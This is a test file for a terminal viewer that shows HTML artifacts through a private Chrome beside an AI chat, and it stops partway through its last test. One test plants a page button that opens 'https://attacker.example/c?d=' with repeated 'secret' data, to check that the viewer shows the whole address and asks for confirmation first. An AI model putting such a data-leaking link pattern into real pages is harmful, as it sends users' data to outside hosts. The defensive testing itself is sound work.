import assert from "node:assert/strict";
import fs, { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { syncBuiltinESMExports } from "node:module";
import { join } from "node:path";
import { test } from "node:test";
import { stripVTControlCharacters as strip } from "node:util";
import { setEnv, tempDir } from "../../../../scripts/pi/testkit/files.mjs";
import { until } from "../../../../scripts/pi/testkit/wait.mjs";
import { artifactTool } from "../../src/artifacts/tool.ts";
import { Chrome } from "../../src/browser/chrome.ts";
import { PageControls } from "../../src/browser/page-input.ts";
import { PageReplies } from "../../src/browser/page-replies.ts";
import { PageServer } from "../../src/browser/page-server.ts";
import { PageSession } from "../../src/browser/page-session.ts";
import { FilePage } from "../../src/browser/page.ts";
import { PageBrowser } from "../../src/browser/pages.ts";
import { Panel } from "../../src/pane/dock.ts";
import { fileItem } from "../../src/viewer/media.ts";
import { SessionViewer } from "../../src/viewer/session-viewer.ts";
import { PageStage } from "../../src/viewer/stage-page.ts";
import { TerminalDisplay } from "../../src/viewer/terminal-display.ts";
import { tui } from "../support/host.mjs";
import { writePdf } from "../support/pdf.mjs";
import { sessionScope } from "../support/scope.mjs";
import { capabilities, dark, light, regularMode, settle, Terminal } from "../support/viewer.mjs";

const BOARD = `<!doctype html><style>
  body { margin: 0; font: 16px sans-serif } button, input, p, a { position: fixed; left: 100px; width: 300px; height: 40px; margin: 0 }
</style>
<button style="top:40px" onclick="n.textContent = Number(n.textContent) + 1">Count</button><p id=n style="top:100px">0</p>
<button style="top:200px" onclick="artifact.send('count is ' + n.textContent)">Send</button>
<input id=field style="top:300px" oninput="echo.textContent = field.value"><p id=echo style="top:360px"></p>
<p id=scheme style="top:420px"></p>
<a style="top:500px" href="https://a.example/docs?from=page" target=_blank>Docs</a>
<script>const query = matchMedia('(prefers-color-scheme: dark)'); const show = () => { scheme.textContent = query.matches ? 'dark' : 'light'; }; query.onchange = show; show();</script>`;

/** Pi's fullscreen screen of 160×40 cells of 8×16 pixels: beside the chat an artifact gets 79×38 of them, 10×20 CSS pixels each. */
function fixture(t, { mode = "fullscreen", autoOpen = "side", columns = 160, libraries = false } = {}) {
  capabilities(t);
  const directory = tempDir(t);
  const terminal = Object.assign(new Terminal(), { columns, rows: 40, kittyProtocolActive: true });
  let screen =
    mode === "fullscreen"
      ? new tui.TuiAltScreen(terminal, false, directory)
      : new tui.TuiMainScreen(terminal, false, directory);
  const editor = {
    focused: false,
    typed: "",
    getText: () => "",
    render: () => ["> "],
    invalidate() {},
    handleInput(data) {
      this.typed += data;
    },
  };
  if (mode === "fullscreen")
    screen.setLayoutRoot(
      new tui.VStack([
        { component: new tui.ScrollView(new tui.Text("chat", 0, 0), { primary: true }), basis: 0, grow: 1 },
        { component: editor },
      ]),
    );
  screen.setFocus(editor);
  screen.start();
  const log = [];
  const ui = {
    theme: dark,
    getEditorText: () => "",
    notify: (message) => log.push(["notify", message]),
    custom: (factory) =>
      new Promise((resolve) => {
        let handle;
        handle = screen.showOverlay(
          factory(screen, dark, {}, () => {
            handle?.hide();
            resolve();
          }),
          { width: "100%", maxHeight: "100%" },
        );
      }),
  };
  const scope = sessionScope(directory, {
    screen,
    ui,
    context: { isIdle: () => pi.idle },
    api: {
      sendUserMessage(text) {
        if (failing.send) throw new Error("This context is stale.");
        log.push(["send", text]);
      },
      exec: async (_cmd, args) => {
        log.push(["address", args.at(-1)]);
        return { code: 0 };
      },
    },
    settings: {
      "keys.viewer": "ctrl+shift+v",
      "keys.select": "ctrl+shift+x",
      "keys.reply": "ctrl+shift+r",
      "artifacts.open": autoOpen,
      "artifacts.libraries": libraries,
    },
  });
  scope.copy = async (text) => log.push(["copy", text]);
  const layout = new Panel(scope);
  const viewer = new SessionViewer(
    scope,
    (chat) => new TerminalDisplay(scope, chat, () => {}, layout),
    ({ comment }, aside) => {
      log.push(["quote", comment, aside]);
      return "At your prompt";
    },
  );
  const failing = { send: false },
    pi = { idle: true, signal: undefined };
  Object.defineProperty(scope.ctx, "signal", { get: () => pi.signal });
  t.after(async () => {
    await viewer.dispose();
    screen.stop();
  });
  const file = join(directory, "board.html");
  writeFileSync(file, BOARD);
  // The click requests a window on the next layout. Chrome owns startup and its deadline, not the frame check.
  const requests = t.mock.method(PageBrowser.prototype, "page");
  const opened = async (path = file) => {
    const request = await until(
      () => requests.mock.calls.find((call) => call.arguments[0] === path),
      "the viewer requests the file",
    );
    return request.result;
  };
  /** The pictures of the page that reached the terminal. */
  const frames = () =>
    [...terminal.writes.join("").matchAll(/\x1b_Ga=T,f=100,[^;]*?c=(\d+),r=(\d+)[^;]*;([^\x1b]*)/g)].map((match) => ({
      columns: Number(match[1]),
      rows: Number(match[2]),
      head: Buffer.from(match[3].slice(0, 64), "base64"),
    }));
  const mouse = (code, x, y, end = "M") =>
    terminal.input(`\x1b[<${code};${81 + Math.floor(x / 10) + 1};${1 + Math.floor(y / 20) + 1}${end}`);
  return {
    directory,
    scope,
    terminal,
    get screen() {
      return screen;
    },
    editor,
    viewer,
    layout,
    ui: scope.ctx.ui,
    log,
    failing,
    pi,
    file,
    opened,
    frames,
    until,
    mouse,
    showClosed: () =>
      until(() => !screen.getScreenLines().some((line) => strip(line).includes("Reload")), "the viewer closes"),
    resize: (value) => {
      terminal.columns = value;
      terminal.resize();
      screen.renderNow();
    },
    leaveFullscreen: () => {
      scope.surface.screen = screen = regularMode(screen, directory);
    },
    show: (wants) => viewer.present({ file, title: "Board" }, { picture: false, ...wants }),
    click: async (x, y) => {
      mouse(0, x, y);

      mouse(0, x, y, "m");
    },
    line: (row) => {
      screen.renderNow();
      return strip(screen.getScreenLines().at(row));
    },
    /** The rows of the panel, without its border. */
    panel: () => {
      screen.renderNow();
      return screen.getScreenLines().map((line) => strip(line).slice(81));
    },
  };
}

for (const libraries of [true, false])
  test(`only generated HTML can request libraries; local HTML and SVG stay offline (libraries ${libraries ? "on" : "off"})`, async (t) => {
    const f = fixture(t, { libraries, autoOpen: "off" });
    const requests = [];
    const reads = [];
    const answer = PageServer.prototype.answer;
    t.mock.method(PageServer.prototype, "answer", async function (...args) {
      const result = await answer.apply(this, args);
      if (args[0].request.url.endsWith("/data.txt") && result.responseCode === 200) reads.push(this.address);
      if (result.method !== "Fetch.continueRequest") return result;
      requests.push(args[0].request.url);
      // Answer the request here: even the allowed case never leaves Chrome.
      return { method: "Fetch.fulfillRequest", responseCode: 200, body: "" };
    });
    const tool = artifactTool({
      agentDir: f.directory,
      online: () => f.scope.settings.get("artifacts.libraries"),
      pictures: () => false,
      opening: () => "Open",
      present: (item, wants) => f.viewer.present(item, wants),
    });
    const run = async (args) => (await tool.execute("call", args, undefined, undefined, f.scope.ctx)).content[0].text;
    const url = "https://cdn.jsdelivr.net/example.js";
    const script = `<script>
      fetch("data.txt").then(r => r.text()).then(value => document.body.append(value));
      fetch("${url}", {mode:"no-cors"}).then(() => document.body.append("loaded"), () => document.body.append("blocked"));
    </script>`;
    const html = `<body>${script}</body>`;
    assert.match(await run({ html, title: "Dashboard" }), libraries ? /loaded/ : /blocked/);
    writeFileSync(join(f.directory, "data.txt"), "nearby");
    for (const [name, body] of [
      ["page.html", html],
      ["drawing.svg", `<svg>${script}</svg>`],
    ]) {
      const path = join(f.directory, name);
      writeFileSync(path, body);
      if (name.endsWith(".html")) await f.viewer.openFile(path);
      else await f.viewer.openItems([await fileItem(path)], { by: "click" });
      await f.opened(path);
      await until(() => reads.some((url) => url.endsWith("/" + name)), "the clicked file reads its neighbor");
      const text = await run({ path });
      assert.match(text, /nearby/);
      assert.match(text, /as the user has it now/);
      assert.match(text, /blocked/);
    }
    assert.deepEqual(requests, libraries ? [url] : []);
  });

test("a click starts one private browser without waiting for the first layout", async (t) => {
  const f = fixture(t);
  const launches = t.mock.method(Chrome, "launch");
  const render = PageStage.prototype.render;
  const before = [];
  t.mock.method(PageStage.prototype, "render", function (...args) {
    before.push(launches.mock.callCount());
    return render.apply(this, args);
  });
  assert.equal(launches.mock.callCount(), 0);
  await f.viewer.openFile(f.file);
  await f.opened();
  await until(() => f.frames().length, "first frame");
  assert.equal(before[0], 1);
  assert.equal(launches.mock.callCount(), 1);
});

test("the real viewer negotiates a private PNG and asks for a receipt for every replacement", async (t) => {
  setEnv(t, { SSH_CONNECTION: undefined, SSH_CLIENT: undefined, SSH_TTY: undefined });
  const write = Terminal.prototype.write;
  const frames = [];
  t.mock.method(Terminal.prototype, "write", function (data) {
    write.call(this, data);
    const match = /\x1b_Ga=([qT]),([^;]+),t=f;([^\x1b]+)\x1b\\/.exec(data);
    if (!match) return;
    const [, type, commands, encoded] = match;
    const [, id] = /(?:^|,)i=(\d+)/.exec(commands);
    const png = readFileSync(Buffer.from(encoded, "base64").toString());
    if (type === "T") frames.push({ commands, png });
    if (type === "q" || commands.includes(",q=0")) queueMicrotask(() => this.input(`\x1b_Gi=${id};OK\x1b\\`));
  });
  const f = fixture(t);
  const report = await f.show();
  assert.equal(report.place, "side");
  assert.ok(frames.length, "the first file frame reached the terminal");
  const first = frames.at(-1);
  await f.click(200, 60);
  await until(() => frames.some(({ png }) => !png.equals(first.png)), "the click replaces the pixels");
  for (const { commands, png } of frames) {
    assert.match(commands, /,q=0$/);
    assert.equal(png.readUInt32BE(16), 632);
  }
  assert.equal(f.editor.typed, "");
});

test("a notification for unchanged file metadata cannot restart a live stream", async (t) => {
  const f = fixture(t);
  const watch = fs.watch;
  let changed;
  t.mock.method(fs, "watch", function (path, options, callback) {
    if (path === f.directory) changed = callback;
    return watch(path, options, callback);
  });
  syncBuiltinESMExports();
  t.after(() => {
    t.mock.restoreAll();
    syncBuiltinESMExports();
  });
  const streams = t.mock.method(FilePage.prototype, "show");
  await f.show();
  const stale = t.mock.method(FilePage.prototype, "stale");
  changed("change", "board.html");
  await until(() => stale.mock.callCount(), "the watcher inspected the file");
  assert.equal((await f.show()).kept, true);
  assert.equal(streams.mock.callCount(), 1);
});

test("a new artifact opens beside the chat, is used with the mouse and the keyboard, and sends to the chat", async (t) => {
  const f = fixture(t);
  const windows = t.mock.method(FilePage, "open");
  const report = await f.show();
  assert.equal(report.place, "side");
  assert.deepEqual(report.problems, []);
  assert.deepEqual([report.size.width, report.size.height, report.kept], [790, 760, false]);
  assert.match(report.text, /Count/);
  const [first] = f.frames();
  assert.deepEqual(
    [first.columns, first.rows, first.head.readUInt32BE(16), first.head.readUInt32BE(20)],
    [79, 38, 632, 608],
    "as many pixels as the cells have",
  );
  assert.match(f.line(0), /│ Board .*Reload {2}Select {2}Full {2}Browser {2}More {2}Close/);

  f.terminal.input("x");
  assert.equal(f.editor.typed, "x", "a page that opened by itself leaves the keyboard to the chat");
  const drawn = f.frames().length;
  await f.click(200, 60);
  await f.until(async () => /Count\s+1/.test((await f.show()).text), "the first click reaches Chrome");
  await f.click(200, 60);
  await f.until(() => f.frames().length > drawn, "the page is drawn again");
  const again = await f.until(async () => {
    const report = await f.show();
    return /Count\s+2/.test(report.text) && report;
  }, "the second click reaches Chrome");
  assert.match(again.text, /Count\s+2\s+Send/);
  assert.equal(again.kept, true, "the model sees what the user did");
  await f.click(200, 220);
  await f.until(() => f.log.length, "the page sent a message");
  const message = "From the artifact “Board”:\n\ncount is 2";
  assert.deepEqual(f.log, [["send", message]]);
  assert.match(f.line(-1), /Sending to the chat…/);
  f.viewer.messageStart({ role: "user", content: [{ type: "text", text: message }] });
  assert.match(f.line(-1), /Sent to the chat/, "said once it is there");
  Object.assign(f.pi, { idle: false, signal: new AbortController().signal });
  await f.click(200, 220);
  await f.until(
    () => f.log.length === 2 && /Pi reads the message after its current step/.test(f.line(-1)),
    "a run takes it in",
  );
  f.pi.idle = true;
  await f.click(200, 520);
  await f.until(
    () => /Opened https:\/\/a\.example\/docs\?from=page/.test(f.line(-1)),
    "the viewer says which address the page opened",
  );
  assert.deepEqual(f.log.at(-1), ["address", "https://a.example/docs?from=page"]);
  f.failing.send = true;
  await f.click(200, 220);
  await f.until(() => /The message could not be sent/.test(f.line(-1)), "a message that got lost is said");

  const page = await windows.mock.calls[0].result;
  const focus = Promise.withResolvers();
  const press = page.controls.press.bind(page.controls);
  t.mock.method(page.controls, "press", async (...args) => {
    await focus.promise;
    return press(...args);
  });
  const input = t.mock.method(page.controls, "input");
  await f.click(200, 320);
  f.terminal.input("q");
  await settle();
  const early = input.mock.callCount();
  focus.resolve();
  assert.equal(early, 0, "typing cannot overtake the click that focuses a field");
  await f.until(() => page.controls.field && page.caret, "the field receives focus");
  // The way Pi hands them over, which splits an emoji and a rare character in two.
  for (const key of ["\x1b[105;1:1u", "中", "\x7f", "\x1b[33;2u", ..."😀𠮷".split("")]) f.terminal.input(key);
  await f.until(async () => /qi!😀𠮷/.test((await f.show()).text), "keys reach the field");
  assert.equal(f.editor.typed, "x");
  f.terminal.input("\x1b");
  f.terminal.input("y");
  assert.equal(f.editor.typed, "xy");
});

test("a comment gets what is typed right behind its shortcut, and Escape closes the bar before it leaves the page", async (t) => {
  const f = fixture(t);
  const { act, install } = PageReplies.prototype;
  let replies;
  t.mock.method(PageReplies.prototype, "install", function () {
    replies = this;
    return install.call(this);
  });
  const allowComment = Promise.withResolvers();
  const opening = t.mock.method(PageReplies.prototype, "act", async function (what) {
    await allowComment.promise;
    return act.call(this, what);
  });
  writeFileSync(f.file, `<!doctype html><p style="font: 24px sans-serif">${"grow ".repeat(300)}`);
  await f.show();
  const select = async () => {
    f.mouse(0, 100, 100);
    f.mouse(32, 200, 100);
    f.mouse(32, 300, 100);
    f.mouse(0, 300, 100, "m");
    await f.until(() => replies.open, "the bar beside the selection");
  };
  const { release } = PageControls.prototype;
  const allowRelease = Promise.withResolvers();
  const slow = t.mock.method(PageControls.prototype, "release", async function (...how) {
    await allowRelease.promise;
    return release.apply(this, how);
  });
  // The key and the words are there before the page knows that the button was let go.
  for (const [code, x, end] of [
    [0, 100],
    [32, 200],
    [32, 300],
    [0, 300, "m"],
  ])
    f.mouse(code, x, 100, end);
  for (const key of ["\x1b[114;6u", "W", "h", "y", "\r"]) f.terminal.input(key);
  await f.until(() => slow.mock.callCount(), "the drag reaches the browser");
  assert.equal(opening.mock.callCount(), 0, "the comment waits for the release");
  allowRelease.resolve();
  await f.until(() => opening.mock.callCount(), "the shortcut starts opening the comment");
  assert.ok(!f.log.some(([what]) => what === "quote"));
  allowComment.resolve();
  await f.until(() => f.log.some(([what]) => what === "quote"), "the comment is added");
  assert.deepEqual(f.log.at(-1), ["quote", "Why", false]);
  await f.until(() => /At your prompt/.test(f.line(-1)), "the viewer says so");
  // The keyboard repeats a shortcut that is held down, and says when it is let go.
  for (const key of ["\x1b[114;6:2u", "\x1b[114;6:3u"]) f.terminal.input(key);
  assert.equal(opening.mock.callCount(), 1);
  slow.mock.restore();
  await select();
  f.terminal.input("\x1b");
  await f.until(() => !replies.open, "the bar is closed");
  f.terminal.input("x");
  assert.equal(f.editor.typed, "", "the page still has the keyboard");
  f.terminal.input("\x1b");
  f.terminal.input("y");
  assert.equal(f.editor.typed, "y");
  f.terminal.input("\x1b[114;6u");
  assert.deepEqual(f.log.filter(([what]) => what === "quote").length, 1, "the shortcut is the chat's again");
});

test("a key of the viewer acts once, and not again when it is let go", async (t) => {
  const f = fixture(t);
  await f.show();
  await f.opened();
  await f.click(400, 300);
  const zoomed = (to) => f.until(() => f.line(-1).includes(` at ${to}%`), `the page at ${to}%`);
  for (const key of ["\x1b[61;5u", "\x1b[61;5:3u"]) f.terminal.input(key);
  await zoomed(110);
  f.terminal.input("\x1b[61;5:2u");
  await zoomed(125);
});

test("Select and its key change only the page, and Escape leaves the viewer on the page", async (t) => {
  const f = fixture(t);
  await f.show();
  const page = await f.opened();
  const title = f.line(0);
  const x = title.indexOf("Select");
  assert.ok(x > 0, title);
  for (const end of ["M", "m"]) f.terminal.input("\x1b[<0;" + (x + 1) + ";1" + end);
  await f.until(() => page.replies.selecting, "Select in the title switches on block selection");
  assert.match(f.line(0), /Done/);
  await f.click(200, 60);
  await f.until(async () => /Count/.test(await page.controls.selection()), "the button is selected");
  assert.match((await f.show()).text, /Count\s+0/);
  for (const key of ["\x1b[120;6u", "\x1b[120;6:2u", "\x1b[120;6:3u"]) f.terminal.input(key);
  await f.until(() => !page.replies.selecting, "the shortcut leaves selection only once");
  f.terminal.input("\x1b[120;6u");
  await f.until(() => page.replies.selecting, "the shortcut brings it back");
  assert.match(await page.controls.selection(), /Count/);
  f.terminal.input("\x1b");
  await f.until(() => !page.replies.selecting, "Escape ends selection");
  assert.equal(f.editor.typed, "");
  assert.match(f.line(0), /Select/);
});

test("a label in the chat leads to its passage in the page that is open, also in one the model made", async (t) => {
  const f = fixture(t);
  const opened = t.mock.method(FilePage, "open");
  const sessions = t.mock.method(PageSession, "open");
  writeFileSync(f.file, '<!doctype html><p>Top</p><div style="height: 3000px"></div><p>The passage below.</p>');
  await f.viewer.present({ file: f.file, title: "Board", generated: true }, { picture: false });
  const page = await opened.mock.calls[0].result;
  assert.equal(await page.controls.selection(), "");
  await f.viewer.openFile(f.file, { text: "passage below" });
  await f.until(async () => (await page.controls.selection()) === "passage below", "it is selected there");
  assert.equal(opened.mock.callCount(), 1, "no second page of the same file");
  const hiding = t.mock.method(page, "hide");
  f.viewer.toggle();
  await f.showClosed();
  await hiding.mock.calls[0].result;
  const calls = t.mock.method(PageSession.prototype, "callNow");
  await f.viewer.openFile(f.file, { text: "Top" });
  await f.until(() => page.activity.shown, "the old page reopens");
  await f.until(async () => (await page.controls.selection()) === "Top", "also after the viewer was hidden");
  const first = calls.mock.calls.find(
    ({ arguments: [method] }) => method === "Runtime.evaluate" || method === "Page.setWebLifecycleState",
  );
  assert.equal(first.arguments[1].state, "active", "the selection script runs only after wake");
  assert.equal(opened.mock.callCount(), 1);
  // What happens at the prompt while the page sleeps is marked in it when it is back.
  const tab = await sessions.mock.calls[0].result;
  const colored = () => tab.inspect('[...(CSS.highlights.get("pi-reply") ?? [])].join()');
  const source = { kind: "page", title: "Board", path: f.file };
  for (const [quotes, marked] of [
    [[{ id: 1, comment: "", passages: [{ text: "The passage below.", source }] }], "The passage below."],
    [[], ""],
  ]) {
    f.viewer.toggle();
    await f.until(() => !page.activity.shown, "the page sleeps");
    f.viewer.mark(quotes);
    f.viewer.toggle();
    await f.until(() => page.activity.shown, "the page is back");
    await f.until(async () => (await colored()) === marked, `marked: ${marked}`);
  }
});

for (const pane of [false, true])
  test(`Escape dismisses document search and contents before leaving the ${pane ? "pane" : "dock"}`, async (t) => {
    const f = fixture(t);
    const focusChat = t.mock.fn();
    if (pane) {
      f.scope.pane = { focused: true };
      t.mock.method(f.layout, "leave", focusChat);
    }
    const sessions = t.mock.method(PageSession, "open");
    const file = writePdf(join(f.directory, "chapters.pdf"));
    await f.viewer.openItems([await fileItem(file)], { by: "key" });
    await f.opened(file);
    await f.until(() => f.frames().length, "first picture");
    const tab = await sessions.mock.calls[0].result;
    const ready = await f.viewer.present({ file, title: "Chapters" }, { picture: false });
    assert.match(ready.text, /First chapter/);
    const state = (expression) => tab.inspect(expression);
    const search =
      "document.activeElement.type==='search' && document.querySelector('header').hasAttribute('data-finding')";
    const menu = "!document.querySelector('nav.index').hidden";
    const stays = () => {
      assert.equal(f.viewer.state, "shown");
      assert.equal(focusChat.mock.callCount(), 0);
      assert.equal(f.editor.focused, false);
    };
    for (const [key, visible] of [
      ["/", search],
      ["o", menu],
    ]) {
      f.terminal.input(key);
      await until(() => state(visible), "the document control opened");
      if (key === "/") {
        await state(`document.querySelector('button[title="Contents"]').click()`);
        await until(() => state(menu), "contents over an active search");
        f.terminal.input("\x1b");
        await until(
          async () => !(await state(menu)) && (await state(search)),
          "only contents closes and the search regains focus",
        );
        stays();
      }
      f.terminal.input("\x1b");
      stays();
      await until(async () => !(await state(visible)), "the document control closed");
      stays();
    }
    // The two events can arrive in one terminal read, before the toolbar has reported opening.
    const input = t.mock.method(PageControls.prototype, "input");
    f.terminal.input("/");
    f.terminal.input("\x1b");
    stays();
    await until(
      () => input.mock.calls.find(({ arguments: [key] }) => key.key === "Escape"),
      "Escape reaches the just-opened search",
    );
    await until(async () => !(await state(search)), "the rapid shortcut closes the search");
    stays();
    f.terminal.input("\x1b");
    if (pane) await until(() => focusChat.mock.callCount() === 1, "focus returns to chat");
    else await until(() => f.editor.focused, "focus returns to the editor");
    assert.equal(f.viewer.state, "shown", "leaving the keyboard does not close the page");
  });

test("an address the page made is shown in full before it opens, and no key meant for the page says yes to it", async (t) => {
  const f = fixture(t),
    address = `https://attacker.example/c?d=${"secret".repeat(40)}`;
  writeFileSync(
    f.file,
    `<!doctype html><style>body{margin:0}button{position:fixed;left:100px;width:300px;height:40px}</style>
    <button style="top:40px" onclick="window.open('https://attacker.example/c?d=' + 'secret'.repeat(40))">Open</button>
    <button style="top:100px" id=ask onclick="answer.textContent = 'answer: ' + confirm('Delete 14 builds?')">Ask</button><p id=answer style="position:fixed;top:200px"></p>`,
  );
  await f.show();
  const asked = () =>
    f.panel().slice(-10).join("").replace(/\s+/g, "").includes(`Letthepageopenthisaddress?${address}EscnoEnteryes`);
  const ask = async () => {
    await f.click(200, 60);
    await f.until(asked, "the whole address is there to read");
  };
  const gone = () => !/this address\?/.test(f.panel().join("\n"));
  const now = performance.now();
  let elapsed = 0;
  const clock = t.mock.method(performance, "now", () => now + elapsed);
  await ask();
  const press = (word) => {
    const column = f.line(-1).lastIndexOf(word);
    for (const end of ["M", "m"]) f.terminal.input(`\x1b[<0;${column + 1};40${end}`);
  };
  for (const key of ["y", "\r", "\x1b[13;1:3u"]) f.terminal.input(key);
  press("yes");
  assert.ok(asked(), "whoever was typing, or clicks twice, has not read it yet");
  f.terminal.input("a");
  assert.ok(gone(), "and typing on means no");
  await ask();
  elapsed = 1050;
  f.terminal.input("\r");
  clock.mock.restore();
  await f.until(() => f.log.length === 1, "Enter opens it");
  await ask();
  f.terminal.input("\x1b");
  assert.ok(gone());
  await ask();
  await f.until(() => {
    press("yes");
    return f.log.length === 2;
  }, "and so does a click on yes, once there was time to read");
  assert.deepEqual(f.log, [
    ["address", address],
    ["address", address],
  ]);

  f.terminal.input("\t");
  f.terminal.input("\x1b[13u");
  const questioned = () => /Delete 14 builds\?/.test(f.panel().join("\n"));
  await f.until(questioned, "a button pressed with Enter asks");
  for (const event of ["2", "3"]) f.terminal.input(`\x1b[13;1:${event}u`);
  assert.ok(questioned(), "the same Enter, held and let go, is no answer");
  f.terminal.input("\x1b[13u");
  await f.until(async () => /answer: true/.test((await f.show()).text), "the next one is");
});

test("an edited file is shown at once, a new theme reaches the page, and hiding keeps what the user did", async (t) => {
  const f = fixture(t);
  await f.show();
  await f.click(200, 60);
  f.ui.theme = light;
  f.screen.invalidate();
  await f.until(async () => {
    const { text } = await f.show();
    return /light/.test(text) && /Count\s+1/.test(text);
  }, "the page receives the click and follows the theme");
  f.viewer.toggle();
  const drawn = f.frames().length;
  await f.showClosed();
  assert.equal(f.frames().length, drawn, "a closed page sends no pictures");
  f.viewer.toggle();
  f.line(0);
  await f.until(() => f.frames().length > drawn, "it is drawn again");
  assert.match((await f.show()).text, /Count\s+1/);
  writeFileSync(f.file, BOARD.replace(">Count<", ">Edited<"));
  await f.until(() => /Updated/.test(f.line(-1)), "the viewer follows the file");
  assert.match((await f.show()).text, /Edited\s+0/);
});

test("a page on screen follows a new cell size: at once if the user did nothing in it, else as it is until they reload it", async (t) => {
  const f = fixture(t);
  const launches = t.mock.method(Chrome, "launch");
  const started = async (index) =>
    (await until(() => launches.mock.calls[index], "the new screen scale requests a browser")).result;
  await f.show();
  /** What Pi does with an answer to CSI 16 t. */
  const cells = (widthPx, heightPx) => {
    tui.setCellDimensions({ widthPx, heightPx });
    f.screen.invalidate();
    f.screen.renderNow();
  };
  const sizes = () => {
    const { head } = f.frames().at(-1);
    return [head.readUInt32BE(16), head.readUInt32BE(20)];
  };
  assert.deepEqual(sizes(), [79 * 8, 38 * 16]);
  cells(14, 32);
  await started(1);
  await f.until(
    () => String(sizes()) === String([79 * 14, 38 * 32]),
    "the page is drawn with the pixels the cells have now",
  );
  assert.deepEqual([(await f.show()).size.width, (await f.show()).size.height], [Math.round((79 * 14) / 1.6), 760]);
  // The page is 691 CSS pixels wide now, so its cells are 8.75 of them.
  await f.click((200 * 10) / 8.75, 60);
  await f.until(async () => /Count\s+1/.test((await f.show()).text), "the page is used");
  cells(21, 48);
  await f.until(async () => (await f.show()).size.width === Math.round((79 * 21) / 2.4), "the page has its new size");
  assert.match((await f.show()).text, /Count\s+1/, "and still what the user did");
  const [width, height] = sizes();
  assert.ok(width < 79 * 21 && Math.abs(width / height - (79 * 21) / (38 * 48)) < 0.01, "in the right proportions");
  const line = f.line(0),
    reload = line.indexOf("Reload");
  for (const end of ["M", "m"]) f.terminal.input(`\x1b[<0;${reload + 1};1${end}`);
  await started(2);
  await f.until(
    () => Math.abs(sizes()[0] - 79 * 21) < 3 && Math.abs(sizes()[1] - 38 * 48) < 3,
    "and sharp once it is loaded again",
  );
});

test("on a screen wider than a page can be, it is drawn and used in the middle", async (t) => {
  const f = fixture(t, { autoOpen: "full", columns: 430 });
  const report = await f.show();
  assert.deepEqual([report.place, report.size.width], ["full", 2970]);
  assert.match(f.line(5), /^ {66}(?:\u{10eeee}\p{M}*){297}\s*$/u);
  for (const end of ["M", "m"]) f.terminal.input(`\x1b[<0;${66 + 20 + 1};${1 + 3 + 1}${end}`);
  await f.until(async () => /Count\s+1/.test((await f.show()).text), "the press reaches the button");
});

test("hiding the first picture stops the stream but the report still gets the page's late paint", async (t) => {
  const f = fixture(t);
  const loaded = Promise.withResolvers();
  writeFileSync(join(f.directory, "late.txt"), "Finished");
  writeFileSync(
    f.file,
    `<h1 id=h>Initial</h1><script>
    fetch("late.txt").then(r=>r.text()).then(text=>requestAnimationFrame(()=>h.textContent=text));
  </script>`,
  );
  const answer = PageServer.prototype.answer;
  t.mock.method(PageServer.prototype, "answer", async function (request, frame) {
    if (request.request.url.endsWith("/late.txt")) await loaded.promise;
    return answer.call(this, request, frame);
  });
  const pending = f.show();
  await f.opened();
  await until(() => f.frames().length, "first paint");
  f.viewer.toggle();
  loaded.resolve();
  const closed = f.frames().length;
  const report = await pending;
  assert.equal(report.place, "waiting");
  assert.equal(report.text, "Finished");
  assert.equal(f.frames().length, closed);
});

test("a page that waits is announced once the shortcut shows it, not while the model still looks at it", async (t) => {
  const f = fixture(t);
  await f.show();
  const page = await f.opened();
  await f.click(150, 320);
  await until(() => page.caret, "the user is busy in this page");
  const file = join(f.directory, "second.html");
  writeFileSync(file, "<p>The second</p>");
  const read = Promise.withResolvers();
  const describe = FilePage.prototype.describe;
  const reading = t.mock.method(FilePage.prototype, "describe", async function () {
    await read.promise;
    return describe.call(this);
  });
  const report = f.viewer.present({ file, title: "Second" }, { picture: false });
  await until(() => reading.mock.callCount(), "the model looks at the page");
  assert.doesNotMatch(f.line(-1), /ready/);
  read.resolve();
  assert.equal((await report).place, "waiting");
  assert.match(f.line(-1), /“Second” is ready · .*V shows it/);
  f.viewer.toggle();
  assert.match(f.line(0), /Second/);
});

test("a file that changes while its page is away is read when that comes back, which says so", async (t) => {
  const watchers = t.mock.method(fs, "watch");
  syncBuiltinESMExports();
  t.after(() => {
    t.mock.restoreAll();
    syncBuiltinESMExports();
  });
  const f = fixture(t);
  await f.show();
  const page = await f.opened();
  const loads = t.mock.method(page, "load");
  let watched = true;
  watchers.mock.calls
    .find(({ arguments: [path] }) => path === f.directory)
    .result.on("close", () => {
      watched = false;
    });
  f.viewer.toggle();
  await f.showClosed();
  await until(() => !watched && !page.activity.active, "nothing follows a file nobody sees");
  writeFileSync(f.file, BOARD.replace(">Count<", ">Edited<"));
  f.viewer.toggle();
  await f.until(() => /Updated/.test(f.line(-1)), "the page is new, and says so");
  assert.equal(loads.mock.callCount(), 1);
  assert.match((await f.show()).text, /Edited\s+0/);
});

test("a file that is saved while the viewer is away is announced in the chat", async (t) => {
  const home = tempDir(t);
  mkdirSync(join(home, "Downloads"));
  setEnv(t, { HOME: home });
  const f = fixture(t);
  const name = "report-".repeat(11) + "end.spreadsheetdata";
  const script = `<script>const save = () => {
    const link = document.createElement("a");
    link.href = URL.createObjectURL(new Blob(["rows"]));
    link.download = "${name}";
    link.click();
  };</script>`;
  writeFileSync(f.file, BOARD.replace(/onclick="[^"]*"/, 'onclick="save()"') + script);
  const asked = Promise.withResolvers();
  const grants = FilePage.prototype.grants;
  const asks = t.mock.method(FilePage.prototype, "grants", async function (act) {
    await asked.promise;
    return grants.call(this, act);
  });
  await f.show();
  await f.click(200, 60);
  await until(() => asks.mock.callCount(), "the page exports");
  f.viewer.toggle();
  await f.showClosed();
  asked.resolve();
  await until(() => f.log.length, "the user hears of it");
  assert.deepEqual(f.log[0], ["notify", "Saved to ~/Downloads/" + name]);
  assert.equal(readFileSync(join(home, "Downloads", name), "utf8"), "rows");
});

for (const [way, leave, back] of [
  ["Esc over the whole screen", (f) => (f.terminal.input("\x1b[13;3u"), f.line(0), f.terminal.input("\x1b")), () => {}],
  ["a window too narrow for both", (f) => f.resize(80), (f) => f.resize(160)],
])
  test(`${way} closes the dock but not the page: the shortcut brings the entries back`, async (t) => {
    const f = fixture(t);
    await f.show();
    const page = await f.opened();
    await f.click(150, 320);
    await until(() => page.caret, "the field is ready");
    f.terminal.input("q");
    await until(async () => (await page.describe()).text.includes("q"), "the entry");
    leave(f);
    await f.showClosed();
    await until(() => !page.activity.active, "it stands still");
    assert.equal(f.editor.focused, true);
    back(f);
    f.viewer.toggle();
    f.screen.renderNow();
    await until(() => page.activity.shown, "the same page returns");
    assert.match((await page.describe()).text, /q/);
  });

test("a page overtaken before its window arrives loses focus and freezes, not the one replacing it", async (t) => {
  const f = fixture(t);
  let arrived;
